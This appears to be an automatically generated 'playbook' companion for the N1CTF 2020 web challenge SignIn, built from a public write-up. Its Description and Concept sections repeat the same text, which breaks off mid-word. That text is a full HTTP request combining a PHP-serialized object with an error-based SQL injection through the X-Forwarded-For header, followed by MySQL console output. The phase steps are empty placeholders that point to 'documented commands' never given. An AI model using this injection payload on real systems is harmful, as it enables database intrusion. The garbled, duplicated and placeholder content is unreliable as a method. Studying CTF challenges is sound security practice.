# SignIn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EC8155E2C24D5756`
> Repository: Nu1LCTF/n1ctf-2020
> Original path: WEB/SignIn/README.md
> Source: https://github.com/Nu1LCTF/n1ctf-2020/blob/f94ed856f201171b6e9978b3b22a087a7b3e744e/WEB/SignIn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** N 1 CTF 2020
**Difficulty:** 

## Description

payload here： GET /?input=O%3A4%3A%22flag%22%3A1%3A%7Bs%3A2%3A%22ip%22%3BO%3A2%3A%22ip%22%3A0%3A%7B%7D%7D HTTP/1.1 Host: {target_ip} Pragma: no-cache Cache-Control: no-cache Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.75 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9 Accept-Encoding: gzip, deflate X-Forwarded-For: {target_ip}' or updatexml(1,concat(0x7e,(select if((select substr(version(),2,1)='.'),'n1ctf',1))),0) or ' Accept-Language: zh-CN,zh;q=0.9,en;q=0.8 mysql> desc n1key; 2 rows in set (0.00 sec) mysql> select key from n1key; ERROR 1064 (42000): You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use n

## Concept

payload here： GET /?input=O%3A4%3A%22flag%22%3A1%3A%7Bs%3A2%3A%22ip%22%3BO%3A2%3A%22ip%22%3A0%3A%7B%7D%7D HTTP/1.1 Host: {target_ip} Pragma: no-cache Cache-Control: no-cache Upgrade-Insecure-Requests: 1 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.75 Safari/537.36 Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9 Accept-Encoding: gzip, deflate X-Forwarded-For: {target_ip}' or updatexml(1,concat(0x7e,(select if((select substr(version(),2,1)='.'),'n1ctf',1))),0) or ' Accept-Language: zh-CN,zh;q=0.9,en;q=0.8 mysql> desc n1key; 2 rows in set (0.00 sec) mysql> select key from n1key; ERROR 1064 (42000): You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use n

## Objective

Reproduce the documented solution for SignIn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** key is in database,but if u use `select key from n1key`,u cannot find it.Why?

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

## Source

- Repository: `Nu1LCTF/n1ctf-2020`
- Path: `WEB/SignIn/README.md`
- Commit: `f94ed856f201171b6e9978b3b22a087a7b3e744e`
- URL: https://github.com/Nu1LCTF/n1ctf-2020/blob/f94ed856f201171b6e9978b3b22a087a7b3e744e/WEB/SignIn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
